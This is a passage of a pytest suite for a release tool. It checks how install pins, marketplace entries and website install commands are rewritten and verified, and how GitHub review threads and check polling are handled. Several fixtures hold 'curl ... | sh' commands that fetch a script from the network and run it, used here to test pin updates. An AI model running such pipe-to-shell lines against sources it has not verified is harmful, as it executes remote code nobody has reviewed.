    tmp_path: Path, skips: SkipRecorder, capsys: pytest.CaptureFixture[str]
) -> None:
    with pytest.raises(ReleaseError, match="Some verification checks failed"):
        _verify_without_remote(tmp_path, _NO_ORIGIN, skips)

    _assert_failed_checks(
        capsys.readouterr().out, ["GitHub remote"], "no github.com origin"
    )
    assert skips.drain() == ()


def test_phase11_fails_the_github_remote_check_when_the_lookup_fails(
    tmp_path: Path, skips: SkipRecorder, capsys: pytest.CaptureFixture[str]
) -> None:
    with pytest.raises(ReleaseError, match="Some verification checks failed"):
        _verify_without_remote(tmp_path, _origin_timeout(), skips)

    _assert_failed_checks(capsys.readouterr().out, ["GitHub remote"], "timed out")
    assert skips.drain() == ()


def test_land_without_a_github_remote_does_not_claim_the_readme_is_current(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    root = _make_release_project(tmp_path)
    (root / "README.md").write_text(_readme_with_install_url("punt-labs/proj"))
    _git(["add", "."], cwd=str(root))
    _git(["commit", "-m", "stale readme"], cwd=str(root))

    def _no_merge(**_kwargs: object) -> str:
        raise AssertionError("nothing to land without a resolvable remote")

    _readme_pin(detect(root)).land(
        "0.2.0", dry_run=False, merge=_no_merge, resolve_repo=lambda _root: None
    )

    out = _flat(capsys.readouterr().out)
    assert "README already pins the current install SHA" not in out
    assert "README pin not updated" in out


def test_land_dry_run_without_a_github_remote_does_not_claim_current(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    root = _make_release_project(tmp_path)
    (root / "README.md").write_text(_readme_with_install_url("punt-labs/proj"))

    _readme_pin(detect(root)).land(
        "0.2.0",
        dry_run=True,
        merge=_never_merge_pr,
        resolve_repo=lambda _root: None,
    )

    out = _flat(capsys.readouterr().out)
    assert "README already pins the current install SHA" not in out
    assert "README pin not updated" in out


def _never_merge_pr(**_kwargs: object) -> str:
    raise AssertionError("a dry run must not merge")


def test_land_reports_stale_pins_it_could_not_rewrite(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    root = _make_release_project(tmp_path)
    stale = _pin_url("other-org/proj")
    (root / "README.md").write_text(_readme_with_urls(stale))
    _git(["add", "."], cwd=str(root))
    _git(["commit", "-m", "foreign pin"], cwd=str(root))

    _readme_pin(detect(root)).land(
        "0.2.0",
        dry_run=False,
        merge=_never_merge_pr,
        resolve_repo=lambda _root: "punt-labs/proj",
    )

    out = _flat(capsys.readouterr().out)
    assert "README already pins the current install SHA" not in out
    assert "stale install pin" in out


@pytest.mark.parametrize(
    ("url", "slug"),
    [
        pytest.param("org-123@github.com:o/r.git", "o/r", id="any-ssh-user"),
        pytest.param("git@GitHub.com:o/r.git", "o/r", id="mixed-case-host"),
        pytest.param("GITHUB.COM:o/r", "o/r", id="no-user"),
        pytest.param("ssh://git@GitHub.com/o/r.git", "o/r", id="ssh-url"),
    ],
)
def test_scp_style_remotes_parse_for_any_user_and_host_case(
    url: str, slug: str
) -> None:
    parsed = RepoSlug.from_remote_url(url)

    assert parsed is not None
    assert str(parsed) == slug


# --- pins and entries: one rule, full slug ---


def _github_project(tmp_path: Path) -> Path:
    root = _make_release_project(tmp_path)
    _git(
        ["remote", "set-url", "origin", "git@github.com:punt-labs/proj.git"],
        cwd=str(root),
    )
    return root


def test_marketplace_propagation_ignores_a_same_named_repo_of_another_owner(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    root = _github_project(tmp_path)
    foreign = {
        "name": "foreign",
        "version": "0.1.0",
        "source": {"url": "https://github.com/someone-else/proj", "ref": "v0.1.0"},
    }
    ours = {
        "name": "ours",
        "version": "0.1.0",
        "source": {"url": "https://github.com/punt-labs/proj.git", "ref": "v0.1.0"},
    }
    _make_sibling(
        tmp_path,
        "claude-plugins",
        {
            ".claude-plugin/marketplace.json": json.dumps(
                {"plugins": [foreign, ours]}, indent=2
            )
            + "\n"
        },
    )
    monkeypatch.setattr(release, "_sibling_pr_merge", _always_merges_sibling)

    _propagate_marketplace(detect(root), "0.2.0", dry_run=False)

    mp = tmp_path / "claude-plugins" / ".claude-plugin" / "marketplace.json"
    plugins = json.loads(mp.read_text())["plugins"]
    assert [p["version"] for p in plugins] == ["0.1.0", "0.2.0"]


def test_marketplace_propagation_fails_when_only_another_owners_repo_matches(
    tmp_path: Path,
) -> None:
    root = _github_project(tmp_path)
    foreign = {
        "name": "foreign",
        "version": "0.1.0",
        "source": {"url": "https://github.com/someone-else/proj", "ref": "v0.1.0"},
    }
    _make_sibling(
        tmp_path,
        "claude-plugins",
        {".claude-plugin/marketplace.json": json.dumps({"plugins": [foreign]})},
    )

    with pytest.raises(ReleaseError, match="No marketplace entry for proj"):
        _propagate_marketplace(detect(root), "0.2.0", dry_run=False)


def test_phase11_marketplace_check_ignores_a_same_named_repo_of_another_owner(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    root = _setup_fully_passing_verify(tmp_path, "0.1.0")
    foreign = {
        "name": "foreign",
        "version": "0.1.0",
        "source": {"url": "https://github.com/someone-else/proj", "ref": "v0.1.0"},
    }
    marketplace = tmp_path / "claude-plugins" / ".claude-plugin" / "marketplace.json"
    marketplace.write_text(json.dumps({"plugins": [foreign]}))
    _patch_pypi_probe(monkeypatch)

    with pytest.raises(ReleaseError, match="Some verification checks failed"):
        _phase11_verify(detect(root), "0.1.0", dry_run=False)

    _assert_failed_checks(capsys.readouterr().out, ["marketplace"], "no entry for")


def _website_with(tmp_path: Path, install_command: str) -> Path:
    projects = [
        {
            "id": "proj",
            "name": "Café",
            "version": "0.1.0",
            "githubUrl": "https://github.com/punt-labs/proj",
            "installCommand": install_command,
        }
    ]
    _make_sibling(
        tmp_path,
        "public-website",
        {"src/data/projects.json": json.dumps(projects, indent=2) + "\n"},
    )
    return tmp_path / "public-website" / "src" / "data" / "projects.json"


def test_website_propagation_repins_a_release_tag_install_command(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    root = _github_project(tmp_path)
    pj = _website_with(
        tmp_path, f"curl -fsSL {_pin_url('punt-labs/proj', 'v0.1.0')} | sh"
    )
    monkeypatch.setattr(release, "_sibling_pr_merge", _always_merges_sibling)

    _propagate_website(detect(root), "0.2.0", dry_run=False)

    command = json.loads(pj.read_text())[0]["installCommand"]
    assert _pin_url("punt-labs/proj", _current_install_sha(root)) in command


def test_website_propagation_leaves_another_owners_install_command_alone(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    root = _github_project(tmp_path)
    foreign = f"curl -fsSL {_pin_url('someone-else/proj', 'abc1234')} | sh"
    pj = _website_with(tmp_path, foreign)
    monkeypatch.setattr(release, "_sibling_pr_merge", _always_merges_sibling)

    _propagate_website(detect(root), "0.2.0", dry_run=False)

    assert json.loads(pj.read_text())[0]["installCommand"] == foreign


@pytest.mark.parametrize("final_newline", [True, False])
def test_propagation_writes_json_as_found(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, final_newline: bool
) -> None:
    root = _github_project(tmp_path)
    pj = _website_with(tmp_path, "curl -fsSL https://example.test/x | sh")
    text = pj.read_text()
    pj.write_text(text if final_newline else text.rstrip("\n"))
    _git(["add", "."], cwd=str(tmp_path / "public-website"))
    _git(
        ["commit", "--allow-empty", "-m", "newline"],
        cwd=str(tmp_path / "public-website"),
    )
    monkeypatch.setattr(release, "_sibling_pr_merge", _always_merges_sibling)

    _propagate_website(detect(root), "0.2.0", dry_run=False)

    written = pj.read_text()
    assert ("Café" in written, written.endswith("\n")) == (True, final_newline)


def test_marketplace_propagation_keeps_non_ascii_text_as_written(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    root = _github_project(tmp_path)
    entry = {
        "name": "proj",
        "description": "naïve — café",
        "version": "0.1.0",
        "source": {"url": "https://github.com/punt-labs/proj", "ref": "v0.1.0"},
    }
    _make_sibling(
        tmp_path,
        "claude-plugins",
        {".claude-plugin/marketplace.json": json.dumps({"plugins": [entry]}, indent=2)},
    )
    monkeypatch.setattr(release, "_sibling_pr_merge", _always_merges_sibling)

    _propagate_marketplace(detect(root), "0.2.0", dry_run=False)

    mp = tmp_path / "claude-plugins" / ".claude-plugin" / "marketplace.json"
    written = mp.read_text()
    assert ("naïve — café" in written, written.endswith("\n")) == (True, False)


def test_phase2_keeps_non_ascii_text_in_plugin_json(tmp_path: Path) -> None:
    root = _make_release_project(tmp_path)
    manifest = root / ".claude-plugin" / "plugin.json"
    manifest.write_text(
        json.dumps({"name": "t", "version": "0.1.0", "description": "naïve"}, indent=2)
        + "\n"
    )
    _git(["add", "."], cwd=str(root))
    _git(["commit", "-m", "describe"], cwd=str(root))
    _git(["fetch", "origin"], cwd=str(root))

    _bump(root)

    assert "naïve" in manifest.read_text()


# --- timeouts at call sites ---


def _fake_which_cli(_name: str) -> str:
    return "/opt/bin/test-cli"


def test_phase8_runs_the_installed_cli_doctor_under_an_explicit_budget(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    budgets: dict[str, int] = {}

    def run(
        cmd: list[str],
        *,
        cwd: str | None = None,
        timeout: int = timeouts.DEFAULT_RUN,
        check: bool = True,
        capture: bool = True,
        errors: str = "strict",
    ) -> subprocess.CompletedProcess[str]:
        budgets[cmd[-1]] = timeout
        return subprocess.CompletedProcess(cmd, 0, "", "")

    monkeypatch.setattr(shutil, "which", _fake_which_cli)
    ops = _fault_ops(
        rules=[
            FaultRule(
                match=["uv", "tool"],
                times=None,
                response=CompletedProcessSpec(),
            )
        ],
        real_run=run,
        passthrough=[["test-cli", "doctor"]],
    )
    info = detect(_make_release_project(tmp_path))

    _run_phase8(info, ops)

    assert budgets["doctor"] == timeouts.CLI_DOCTOR


# --- review threads: nulls and pagination ---


def _thread_page(ids: list[tuple[str, bool]], *, next_cursor: str | None = None) -> str:
    return json.dumps(
        {
            "data": {
                "repository": {
                    "pullRequest": {
                        "reviewThreads": {
                            "pageInfo": {
                                "hasNextPage": next_cursor is not None,
                                "endCursor": next_cursor,
                            },
                            "nodes": [
                                {"id": tid, "isResolved": done} for tid, done in ids
                            ],
                        }
                    }
                }
            }
        }
    )


def _resolve_threads(
    tmp_path: Path, replies: Sequence[str | tuple[int, str, str]]
) -> list[list[str]]:
    """Run the resolver against scripted ``gh api graphql`` replies, in order.

    A reply is a stdout string (exit 0) or ``(returncode, stdout, stderr)``.
    """
    seen: list[list[str]] = []
    answers = iter(replies)

    def run(
        cmd: list[str],
        *,
        cwd: str | None = None,
        timeout: int = timeouts.DEFAULT_RUN,
        check: bool = True,
        capture: bool = True,
        errors: str = "strict",
    ) -> subprocess.CompletedProcess[str]:
        seen.append(cmd)
        reply = next(answers)
        if isinstance(reply, str):
            return subprocess.CompletedProcess(cmd, 0, reply, "")
        code, out, err = reply
        return subprocess.CompletedProcess(cmd, code, out, err)

    origin = _origin_rule(stdout="git@github.com:o/r.git\n")
    ops = _fault_ops([origin], real_run=run, passthrough=[["gh", "api", "graphql"]])
    PrThreadResolver(GithubRepo(tmp_path, ops=ops), ops=ops).resolve(
        "gh", str(tmp_path), 7
    )
    return seen


def _threads_body(review_threads: str) -> str:
    return (
        '{"data": {"repository": {"pullRequest": '
        f'{{"reviewThreads": {review_threads}}}}}}}}}'
    )


@pytest.mark.parametrize(
    ("body", "warns"),
    [
        pytest.param('{"data": null}', True, id="data"),
        pytest.param('{"data": {"repository": null}}', True, id="repository"),
        pytest.param(
            '{"data": {"repository": {"pullRequest": null}}}', True, id="pull-request"
        ),
        pytest.param(
            '{"data": {"repository": {"pullRequest": {"reviewThreads": null}}}}',
            True,
            id="review-threads",
        ),
        pytest.param("null", True, id="whole-body"),
        # A real reviewThreads object with nothing usable in it is a PR with
        # nothing to resolve: silence is the right answer there.
        pytest.param(_threads_body('{"nodes": null}'), False, id="nodes"),
        pytest.param(_threads_body('{"nodes": [null, 3, {}]}'), False, id="odd"),
    ],
)
def test_a_null_anywhere_in_the_threads_response_resolves_nothing(
    tmp_path: Path, capsys: pytest.CaptureFixture[str], body: str, warns: bool
) -> None:
    seen = _resolve_threads(tmp_path, [body])

    out = _flat(capsys.readouterr().out)
    assert len(seen) == 1  # the listing only: no mutation was attempted
    assert ("merge may fail" in out) is warns
    assert out.count("WARNING") == (1 if warns else 0)


def test_review_threads_are_paged_past_the_first_page(tmp_path: Path) -> None:
    replies = [
        _thread_page([("T1", False), ("T0", True)], next_cursor="CUR1"),
        _thread_page([("T2", False)]),
        "{}",
        "{}",
    ]

    seen = _resolve_threads(tmp_path, replies)

    queries = [cmd[-1] for cmd in seen]
    assert ('after: "CUR1"' in queries[1], len(queries)) == (True, 4)
    assert ('threadId: "T1"' in queries[2], 'threadId: "T2"' in queries[3]) == (
        True,
        True,
    )


# --- GraphQL response failures ---


def test_a_failing_gh_graphql_call_warns_with_the_pr_and_stderr(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    """The real ``gh api graphql`` exits 1 on GraphQL errors.

    Stdout holds the JSON body and stderr ``gh: <message>``; checked against
    the installed gh with a query for a field that does not exist.
    """
    body = json.dumps({"data": None, "errors": [{"message": "rate limited"}]})

    seen = _resolve_threads(tmp_path, [(1, body, "gh: rate limited\n")])

    out = _flat(capsys.readouterr().out)
    assert len(seen) == 1
    assert "WARNING" in out
    assert "PR #7" in out
    assert "gh: rate limited" in out
    assert "merge may fail" in out
    assert "Resolved" not in out


def test_an_unparseable_threads_response_warns(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    _resolve_threads(tmp_path, ["<html>502</html>"])

    out = _flat(capsys.readouterr().out)
    assert "WARNING" in out
    assert "merge may fail" in out


def test_a_partial_resolution_failure_warns_with_the_count_and_is_not_green(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    replies: list[str | tuple[int, str, str]] = [
        _thread_page([("T1", False), ("T2", False)]),
        "{}",
        (1, "", "gh: boom"),
    ]

    _resolve_threads(tmp_path, replies)

    out = _flat(capsys.readouterr().out)
    assert "WARNING" in out
    assert "1/2" in out
    assert "merge may fail" in out
    assert "✓ Resolved" not in out


def test_a_total_resolution_failure_warns_and_prints_no_ok(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    replies: list[str | tuple[int, str, str]] = [
        _thread_page([("T1", False)]),
        (1, "", "gh: boom"),
    ]

    _resolve_threads(tmp_path, replies)

    out = _flat(capsys.readouterr().out)
    assert "WARNING" in out
    assert "0/1" in out
    assert "✓" not in out


@pytest.mark.parametrize("repeat", [False, True])
def test_a_next_page_without_a_usable_cursor_warns(
    tmp_path: Path, capsys: pytest.CaptureFixture[str], repeat: bool
) -> None:
    first = _thread_page([("T1", False)], next_cursor="CUR1")
    second = (
        _thread_page([("T2", False)], next_cursor="CUR1")
        if repeat
        else json.dumps(
            {
                "data": {
                    "repository": {
                        "pullRequest": {
                            "reviewThreads": {
                                "pageInfo": {"hasNextPage": True, "endCursor": None},
                                "nodes": [],
                            }
                        }
                    }
                }
            }
        )
    )

    _resolve_threads(tmp_path, [first, second, "{}", "{}"])

    out = _flat(capsys.readouterr().out)
    assert "WARNING" in out
    assert "more review threads" in out


@pytest.mark.parametrize(
    "body",
    [
        pytest.param('{"data": {"repository": {"pullRequest": null}}}', id="no-pr"),
        pytest.param(_threads_body("null"), id="null-threads"),
        pytest.param(_threads_body("[]"), id="list-threads"),
    ],
)
def test_threads_response_without_a_threads_object_warns(
    tmp_path: Path, capsys: pytest.CaptureFixture[str], body: str
) -> None:
    _resolve_threads(tmp_path, [body])

    out = _flat(capsys.readouterr().out)
    assert "reviewThreads" in out
    assert "merge may fail" in out


def test_unexpected_check_structure_fails_after_five_strikes(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    sleeps: list[float] = []

    def record_sleep(seconds: float) -> None:
        sleeps.append(seconds)

    monkeypatch.setattr("time.sleep", record_sleep)

    def fake_run(cmd: list[str], **_kwargs: object) -> subprocess.CompletedProcess[str]:
        body = '{"data": {"repository": null}}' if "graphql" in cmd else ""
        return subprocess.CompletedProcess(cmd, 0, body, "")

    monkeypatch.setattr(release, "_run", fake_run)
    monkeypatch.setattr(release, "_get_github_repo", _fake_get_github_repo)

    with pytest.raises(ReleaseError, match=r"structure 5 consecutive times.*shape"):
        _wait_for_required_checks("gh", "/tmp", 42)

    assert len(sleeps) == 4


def test_phase11_records_a_skip_when_a_bare_project_has_no_github_remote(
    tmp_path: Path, skips: SkipRecorder
) -> None:
    root = tmp_path / "bare"
    root.mkdir()
    _init_git_repo(root)
    (root / "pyproject.toml").write_text(
        '[project]\nname = "bare"\nversion = "0.1.0"\n'
    )
    (root / "CHANGELOG.md").write_text("## [0.1.0] - 2026-01-01\n\n- x\n")
    _git(["add", "."], cwd=str(root))
    _git(["commit", "-m", "bare"], cwd=str(root))
    _git(["tag", "v0.1.0"], cwd=str(root))
    # The website check applies only when the optional sibling is present.
    _make_sibling(
        tmp_path,
        "public-website",
        {"src/data/projects.json": json.dumps([{"id": "bare", "version": "0.1.0"}])},
    )
    ops = _fault_ops(
        [
            _NO_ORIGIN,
            FaultRule(match=["uv", "pip", "install"], response=CompletedProcessSpec()),
        ]
    )

    Phase11Verify(detect(root), "0.1.0", dry_run=False, ops=ops, skips=skips).run()

    (notice,) = skips.drain()
    assert "website" in notice and "no github.com origin" in notice


def test_phase8_doctor_timeout_warns_and_does_not_abort(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """The doctor is informational: a hang after publishing must not abort."""

    def run(
        cmd: list[str],
        *,
        cwd: str | None = None,
        timeout: int = timeouts.DEFAULT_RUN,
        check: bool = True,
        capture: bool = True,
        errors: str = "strict",
    ) -> subprocess.CompletedProcess[str]:
        if cmd[-1] == "doctor":
            raise subprocess.TimeoutExpired(cmd, timeout)
        return subprocess.CompletedProcess(cmd, 0, "", "")

    monkeypatch.setattr(shutil, "which", _fake_which_cli)
    ops = _fault_ops(
        rules=[
            FaultRule(
                match=["uv", "tool"],
                times=None,
                response=CompletedProcessSpec(),
            )
        ],
        real_run=run,
        passthrough=[["test-cli", "doctor"]],
    )
    info = detect(_make_release_project(tmp_path))

    _run_phase8(info, ops)

    out = _flat(capsys.readouterr().out)
    assert "doctor did not finish" in out
    assert "Keeping the published release" in out


# --- Phase 2 keeps each file's line endings and BOM ---


def test_phase2_keeps_crlf_and_the_bom_in_every_file_it_rewrites(
    tmp_path: Path,
) -> None:
    root = _make_release_project(tmp_path)
    _use_punt_prefixed_name(root)
    _write_template_pin(
        root,
        "src/test_pkg/data/notify.yml",
        f"steps:\n  - run: uvx --from {_OWN_PKG}==0.1.0 test-cli\n",
    )
    boms = {
        "pyproject.toml": "",
        "src/test_pkg/__init__.py": "\ufeff",
        "install.sh": "",
        ".claude-plugin/plugin.json": "\ufeff",
        "src/test_pkg/data/notify.yml": "\ufeff",
    }
    for rel, bom in boms.items():
        path = root / rel
        text = path.read_bytes().decode().replace("\r\n", "\n").replace("\n", "\r\n")
        path.write_bytes((bom + text).encode())
    _git(["add", "."], cwd=str(root))
    _git(["commit", "-m", "crlf"], cwd=str(root))
    _git(["fetch", "origin"], cwd=str(root))

    _bump(root)

    for rel, bom in boms.items():
        data = (root / rel).read_bytes().decode()
        assert "0.2.0" in data, rel
        assert data.startswith(bom), rel
        assert "\n" not in data.replace("\r\n", ""), rel


def test_phase11_reads_a_bom_plugin_manifest_and_release_files(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    root = _setup_fully_passing_verify(tmp_path, "0.1.0")
    manifest = root / ".claude-plugin" / "plugin.json"
    body = manifest.read_text().replace("\n", "\r\n")
    manifest.write_bytes(("\ufeff" + body).encode())
    init = root / "src" / "test_pkg" / "__init__.py"
    init.write_bytes(("\ufeff" + init.read_text()).encode())
    _git(["add", "."], cwd=str(root))
    _git(["commit", "-m", "bom files"], cwd=str(root))
    _patch_pypi_probe(monkeypatch)

    _phase11_verify(detect(root), "0.1.0", dry_run=False)  # must not raise


def test_project_info_reads_a_bom_plugin_manifest(tmp_path: Path) -> None:
    root = _make_release_project(tmp_path)
    manifest = root / ".claude-plugin" / "plugin.json"
    manifest.write_bytes(("\ufeff" + manifest.read_text()).encode())

    project = ReleaseProject(detect(root), ops=_fault_ops())

    assert (project.version(), project.marketplace_name()) == ("0.1.0", "test")


def test_marketplace_pin_check_reads_a_bom_manifest_from_git(tmp_path: Path) -> None:
    body = json.dumps(
        {"plugins": [{"name": "proj", "version": "0.1.0", "source": {"ref": "v0.1.0"}}]}
    )
    ops = _fault_ops(
        [
            FaultRule(
                match=["git", "show"],
                response=CompletedProcessSpec(stdout="\ufeff" + body),
            )
        ]
    )
    matcher = EntryMatcher("punt-labs", "proj", frozenset({"proj"}))

    passed, _detail = MarketplacePinCheck(matcher, "0.1.0", "v0.1.0", ops=ops).run(
        tmp_path, "abc1234"
    )

    assert passed


def _pending_checks() -> str:
    node: dict[str, object] = {
        "name": "ci",
        "isRequired": True,
        "conclusion": None,
        "status": "IN_PROGRESS",
    }
    return json.dumps(_graphql_checks_response([node]))


def _passed_checks() -> str:
    node: dict[str, object] = {
        "name": "ci",
        "isRequired": True,
        "conclusion": "success",
        "status": "COMPLETED",
    }
    return json.dumps(_graphql_checks_response([node]))


def test_a_valid_response_resets_the_structure_strike_count(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    bad = '{"data": {"repository": null}}'
    replies = iter([bad] * 4 + [_pending_checks()] + [bad] * 4 + [_passed_checks()])

    def no_sleep(_seconds: float) -> None:
        return None

    def fake_run(cmd: list[str], **_kwargs: object) -> subprocess.CompletedProcess[str]:
        body = next(replies) if "graphql" in cmd else ""
        return subprocess.CompletedProcess(cmd, 0, body, "")

    monkeypatch.setattr("time.sleep", no_sleep)
    monkeypatch.setattr(release, "_run", fake_run)
    monkeypatch.setattr(release, "_get_github_repo", _fake_get_github_repo)

    _wait_for_required_checks("gh", "/tmp", 42)  # must not abort

    assert next(replies, None) is None  # every scripted reply was consumed


# --- the other rewriters keep CRLF and the BOM ---


def _crlf_bom(text: str) -> str:
    return "\ufeff" + text.replace("\n", "\r\n")


def _assert_crlf_bom(path: Path, *, contains: str) -> None:
    data = path.read_bytes().decode()
    assert data.startswith("\ufeff")
    assert "\n" not in data.replace("\r\n", "")
    assert contains in data


def test_readme_pin_bump_keeps_crlf_and_the_bom(tmp_path: Path) -> None:
    root = _make_release_project(tmp_path)
    readme = root / "README.md"
    readme.write_bytes(_crlf_bom(_readme_with_install_url("punt-labs/proj")).encode())

    _bump_with_slug(root, "punt-labs/proj")

    _assert_crlf_bom(readme, contains=_current_install_sha(root))


def test_install_all_and_profile_propagation_keep_crlf_and_the_bom(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    root = _github_project(tmp_path)
    sibling = _make_sibling(
        tmp_path,
        ".github",
        {
            "install-all.sh": _crlf_bom(
                '#!/bin/sh\nGH="https://raw.githubusercontent.com/punt-labs"\n'
                'curl -fsSL "$GH/proj/aabb001/install.sh" | sh\n'
            ),
            "profile/README.md": _crlf_bom(
                "# Org\n\n"
                "curl https://raw.githubusercontent.com/punt-labs/.github/abc1234"
                "/install-all.sh | sh\n"
            ),
        },
    )
    monkeypatch.setattr(release, "_sibling_pr_merge", _always_merges_sibling)

    _propagate_install_all(detect(root), "0.2.0", dry_run=False)

    install_sha = _current_install_sha(root)
    profile_sha = _git_out(
        ["log", "-1", "--format=%h", "--", "install-all.sh"], cwd=str(sibling)
    )
    _assert_crlf_bom(sibling / "install-all.sh", contains=install_sha)
    _assert_crlf_bom(sibling / "profile" / "README.md", contains=profile_sha)


_ROLLUP_BAD = '{"data": {"repository": null}}'


def _rollup_response(rollup: object) -> str:
    return json.dumps(
        {
            "data": {
                "repository": {
                    "pullRequest": {
                        "baseRefName": "main",
                        "commits": {
                            "nodes": [{"commit": {"statusCheckRollup": rollup}}]
                        },
                    }
                }
            }
        }
    )


def test_a_null_rollup_poll_resets_the_structure_strike_run(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A null rollup parses into the expected shape, so it ends a strike run.

    Four unexpected responses, a null rollup, four more: never five in a row.
    """

    def no_sleep(_seconds: float) -> None:
        return None

    monkeypatch.setattr("time.sleep", no_sleep)
    passing = _rollup_response(
        {
            "contexts": {
                "nodes": [
                    {
                        "name": "ci",
                        "isRequired": True,
                        "conclusion": "SUCCESS",
                        "status": "COMPLETED",
                    }
                ]
            }
        }
    )
    answers = iter(
        [_ROLLUP_BAD] * 4 + [_rollup_response(None)] + [_ROLLUP_BAD] * 4 + [passing]
    )

    def fake_run(cmd: list[str], **_kwargs: object) -> subprocess.CompletedProcess[str]:
        body = next(answers) if "graphql" in cmd and "rulesets" not in cmd else ""
        return subprocess.CompletedProcess(cmd, 0, body, "")

    monkeypatch.setattr(release, "_run", fake_run)
    monkeypatch.setattr(release, "_get_github_repo", _fake_get_github_repo)

    _wait_for_required_checks("gh", "/tmp", 42)  # does not raise


# --- one currency predicate per pin kind ---


def test_bump_rewrites_a_pin_that_only_shares_a_prefix_with_the_install_sha(
    tmp_path: Path,
) -> None:
    """``<install sha>f00`` starts with the right characters and names no commit.

    A textual prefix test called it current and left it in the README, where
    Phase 11's rev-parse comparison then failed it. The writer must use the
    same resolve-and-compare, so it repairs what the verifier flags.
    """
    root = _make_release_project(tmp_path)
    sha = _current_install_sha(root)
    (root / "README.md").write_text(
        _readme_with_urls(_pin_url("punt-labs/proj", sha + "f00"))
    )

    changed = _bump_with_slug(root, "punt-labs/proj")

    assert changed is True
    assert _pin_url("punt-labs/proj", sha) in (root / "README.md").read_text()


def test_bump_leaves_a_full_length_pin_of_the_current_commit_alone(
    tmp_path: Path,
) -> None:
    root = _make_release_project(tmp_path)
    full = _git_out(["log", "-1", "--format=%H", "--", "install.sh"], cwd=str(root))
    readme = _readme_with_urls(_pin_url("punt-labs/proj", full))
    (root / "README.md").write_text(readme)

    result = _readme_pin(detect(root)).bump(
        "0.2.0", dry_run=False, resolve_repo=lambda _root: "punt-labs/proj"
    )

    assert (result.changed, result.stale) == (False, ())
    assert (root / "README.md").read_text() == readme


def test_phase11_verify_fails_on_a_second_stale_install_all_line(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    version = "0.1.0"
    root = _setup_fully_passing_verify(tmp_path, version)
    sibling = tmp_path / ".github"
    first_commit = _git_out(["rev-list", "--max-parents=0", "HEAD"], cwd=str(root))
    install_all = sibling / "install-all.sh"
    install_all.write_text(
        install_all.read_text()
        + f'curl -fsSL "$GH/proj/{first_commit}/install.sh" | sh\n'
    )
    _git(["add", "install-all.sh"], cwd=str(sibling))
    _git(["commit", "-m", "second, stale line"], cwd=str(sibling))
    _patch_pypi_probe(monkeypatch)

    with pytest.raises(ReleaseError, match="Some verification checks failed"):
        _phase11_verify(detect(root), version, dry_run=False)

    _assert_failed_checks(capsys.readouterr().out, ["install-all.sh"], first_commit[:7])


def test_phase11_verify_fails_when_the_pinned_install_sh_has_a_stale_unquoted_version(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    version = "0.1.0"
    root = _setup_fully_passing_verify(tmp_path, version)
    d = str(root)
    sibling = tmp_path / ".github"
    sd = str(sibling)
    install_sh = root / "install.sh"
    install_sh.write_text(install_sh.read_text() + "VERSION=0.0.9\n")
    _git(["add", "install.sh"], cwd=d)
    _git(["commit", "-m", "stale unquoted re-pin"], cwd=d)
    _git(["tag", "-f", f"v{version}"], cwd=d)
    new_sha = _git_out(["log", "-1", "--format=%H", "--", "install.sh"], cwd=d)
    install_all = sibling / "install-all.sh"
    install_all.write_text(
        re.sub(r"/proj/[0-9a-f]{40}/", f"/proj/{new_sha}/", install_all.read_text())
    )
    _git(["add", "install-all.sh"], cwd=sd)
    _git(["commit", "-m", "pin the stale install.sh"], cwd=sd)
    (sibling / "profile" / "README.md").write_text(
        "curl -fsSL https://raw.githubusercontent.com/punt-labs/.github/"
        f"{_get_install_all_sha(sibling)}/install-all.sh | sh\n"
    )
    _git(["add", "profile/README.md"], cwd=sd)
    _git(["commit", "-m", "repin the profile"], cwd=sd)
    _patch_pypi_probe(monkeypatch)

    with pytest.raises(ReleaseError, match="Some verification checks failed"):
        _phase11_verify(detect(root), version, dry_run=False)

    _assert_failed_checks(
        capsys.readouterr().out,
        ["install.sh", "install-all.sh"],
        f"SHA={new_sha[:7]}",
        on="install-all.sh",
    )


def test_phase11_verify_fails_when_any_profile_pin_is_stale(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    version = "0.1.0"
    root = _setup_fully_passing_verify(tmp_path, version)
    sibling = tmp_path / ".github"
    sd = str(sibling)
    current = _get_install_all_sha(sibling)
    stale_content = (
        '#!/bin/sh\nGH="https://raw.githubusercontent.com/punt-labs"\n'
        'curl -fsSL "$GH/proj/aabb001/install.sh" | sh\n'
    )
    current_content = (sibling / "install-all.sh").read_text()
    (sibling / "install-all.sh").write_text(stale_content)
    _git(["add", "install-all.sh"], cwd=sd)
    _git(["commit", "-m", "stale entry"], cwd=sd)
    stale_commit = _git_out(["rev-parse", "HEAD"], cwd=sd)
    (sibling / "install-all.sh").write_text(current_content)
    _git(["add", "install-all.sh"], cwd=sd)
    _git(["commit", "-m", "current entry"], cwd=sd)
    (sibling / "profile" / "README.md").write_text(
        "# Punt Labs\n\n"
        "curl -fsSL https://raw.githubusercontent.com/punt-labs/.github/"
        f"{current}/install-all.sh | sh\n"
        "curl -fsSL https://raw.githubusercontent.com/punt-labs/.github/"
        f"{stale_commit}/install-all.sh | sh\n"
    )
